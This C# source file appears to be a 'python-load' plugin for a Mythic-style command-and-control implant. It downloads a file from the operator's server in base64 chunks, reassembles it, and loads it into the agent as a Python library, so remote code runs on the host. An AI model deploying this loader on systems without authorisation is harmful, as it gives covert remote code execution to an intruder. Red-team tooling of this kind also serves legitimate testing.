using System.Collections.Concurrent;
using System.Text.Json;
using System.Text.Json.Serialization;
using Agent.Interfaces;
using Agent.Models;
using Agent.Utilities;

namespace Agent
{
    internal sealed class PythonLoadOutput
    {
        [JsonPropertyName("loaded")]
        public bool Loaded { get; set; }

        [JsonPropertyName("file_id")]
        public string FileId { get; set; } = string.Empty;

        [JsonPropertyName("bytes")]
        public int Bytes { get; set; }

        [JsonPropertyName("error")]
        [JsonIgnore(Condition = JsonIgnoreCondition.WhenWritingNull)]
        public string? Error { get; set; }
    }

    [JsonSourceGenerationOptions(WriteIndented = false)]
    [JsonSerializable(typeof(PythonLoadOutput))]
    internal partial class PythonLoadJsonContext : JsonSerializerContext
    {
    }

    public class Plugin : IFilePlugin
    {
        public string Name => "python-load";
        private IMessageManager messageManager { get; set; }
        private IPythonManager pythonManager { get; set; }
        private IAgentConfig agentConfig { get; set; }
        private ConcurrentDictionary<string, ServerUploadJob> uploadJobs { get; set; }
        private ConcurrentDictionary<string, List<byte>> _streams { get; set; }

        public Plugin(IMessageManager messageManager, IAgentConfig config, ILogger logger, ITokenManager tokenManager, ISpawner spawner, IPythonManager pythonManager)
        {
            this.messageManager = messageManager;
            this.pythonManager = pythonManager;
            this.agentConfig = config;
            this.uploadJobs = new ConcurrentDictionary<string, ServerUploadJob>();
            this._streams = new ConcurrentDictionary<string, List<byte>>();
        }

        public async Task Execute(ServerJob job)
        {
            PythonLoadArgs? pyArgs;
            try
            {
                pyArgs = WireJson.Deserialize<PythonLoadArgs>(job.task.parameters);
            }
            catch (Exception e)
            {
                messageManager.WriteError(job.task.id, $"Failed to parse args: {e.Message}", "invalid_arguments");
                return;
            }

            if (pyArgs is null || string.IsNullOrEmpty(pyArgs.file))
            {
                messageManager.WriteError(job.task.id, "Failed to parse args.", "invalid_arguments");
                return;
            }

            //Start Download
            ServerUploadJob uploadJob = new ServerUploadJob(job, agentConfig.chunk_size);
            uploadJob.file_id = pyArgs.file;
            uploadJob.chunk_num = 1;
            //Add job to our tracker
            if (!uploadJobs.TryAdd(job.task.id, uploadJob))
            {
                messageManager.WriteError(job.task.id, "Failed to add job to tracker.", "tracker_error");
                return;
            }

            _streams[job.task.id] = new List<byte>();

            //Officially kick off file upload with Mythic
            messageManager.AddTaskResponse(new UploadTaskResponse
            {
                task_id = job.task.id,
                upload = new UploadTaskResponseData
                {
                    chunk_size = uploadJob.chunk_size,
                    chunk_num = uploadJob.chunk_num,
                    file_id = uploadJob.file_id,
                    full_path = string.Empty,
                },
                user_output = string.Empty
            }.ToJson());
        }

        public async Task HandleNextMessage(ServerTaskingResponse response)
        {
            ServerUploadJob? uploadJob = this.GetJob(response.task_id);

            //Did we get an upload job
            if (uploadJob is null)
            {
                messageManager.WriteError(response.task_id, "Failed to get job", "job_not_found");
                return;
            }

            //Did user request cancellation of the job?
            if (uploadJob.cancellationtokensource.IsCancellationRequested)
            {
                this.CleanupUploadJob(response.task_id);
                messageManager.WriteError(response.task_id, "Cancellation Requested", "cancelled");
                return;
            }

            //Update the chunks required for the upload
            if (uploadJob.total_chunks == 0)
            {
                if (response.total_chunks == 0)
                {
                    this.CleanupUploadJob(response.task_id);
                    messageManager.WriteError(response.task_id, "Failed to get number of chunks", "invalid_chunks");
                    return;
                }

                uploadJob.total_chunks = response.total_chunks; //Set the number of chunks provided to us from the server
            }

            //Did we get chunk data?
            if (String.IsNullOrEmpty(response.chunk_data)) //Handle our current chunk
            {
                this.CleanupUploadJob(response.task_id);
                messageManager.WriteError(response.task_id, "No chunk data received.", "missing_chunk_data");
                return;
            }

            byte[] decodedChunk;
            try
            {
                decodedChunk = Convert.FromBase64String(response.chunk_data);
            }
            catch (FormatException ex)
            {
                this.CleanupUploadJob(response.task_id);
                messageManager.WriteError(response.task_id, $"Failed to decode chunk data: {ex.Message}", "invalid_base64");
                return;
            }

            //Write the chunk data to our stream
            if (!this.HandleNextChunk(decodedChunk, response.task_id))
            {
                this.CleanupUploadJob(response.task_id);
                messageManager.WriteError(response.task_id, "Failed to process message.", "chunk_processing_failed");
                return;
            }

            //Increment chunk number for tracking
            uploadJob.chunk_num++;

            //Prepare response to Mythic
            UploadTaskResponse ur = new UploadTaskResponse()
            {
                task_id = response.task_id,
                status = $"Processed {uploadJob.chunk_num}/{uploadJob.total_chunks}",
                upload = new UploadTaskResponseData
                {
                    chunk_num = uploadJob.chunk_num,
                    file_id = uploadJob.file_id,
                    chunk_size = uploadJob.chunk_size,
                    full_path = uploadJob.path
                }
            };

            //Check if we're done
            if (response.chunk_num == uploadJob.total_chunks)
            {
                byte[] fContents = Array.Empty<byte>();
                if (_streams.TryGetValue(response.task_id, out var buf))
                {
                    lock (buf)
                    {
                        fContents = buf.ToArray();
                    }
                }

                bool loaded = false;
                string? loadError = null;
                try
                {
                    loaded = pythonManager.LoadPyLib(fContents);
                    if (!loaded)
                    {
                        loadError = "Failed to load lib.";
                    }
                }
                catch (Exception ex)
                {
                    loaded = false;
                    loadError = ex.Message;
                }
                finally
                {
                    this.CleanupUploadJob(response.task_id);
                }

                string outputJson = JsonSerializer.Serialize(
                    new PythonLoadOutput
                    {
                        Loaded = loaded,
                        FileId = uploadJob.file_id,
                        Bytes = fContents.Length,
                        Error = loadError,
                    },
                    PythonLoadJsonContext.Default.PythonLoadOutput);

                ur = new UploadTaskResponse()
                {
                    task_id = response.task_id,
                    upload = new UploadTaskResponseData
                    {
                        file_id = uploadJob.file_id,
                        full_path = uploadJob.path,
                    },
                    user_output = outputJson,
                    status = loaded ? string.Empty : "error",
                    completed = true
                };
            }

            //Return response
            messageManager.AddTaskResponse(ur.ToJson());
        }

        private bool HandleNextChunk(byte[] bytes, string task_id)
        {
            if (!_streams.TryGetValue(task_id, out var stream))
            {
                return false;
            }

            lock (stream)
            {
                stream.AddRange(bytes);
            }

            return true;
        }

        private ServerUploadJob? GetJob(string task_id)
        {
            return this.uploadJobs.TryGetValue(task_id, out var job) ? job : null;
        }

        private void CleanupUploadJob(string task_id)
        {
            uploadJobs.TryRemove(task_id, out _);
            _streams.TryRemove(task_id, out _);
            this.messageManager.CompleteJob(task_id);
        }
    }
}
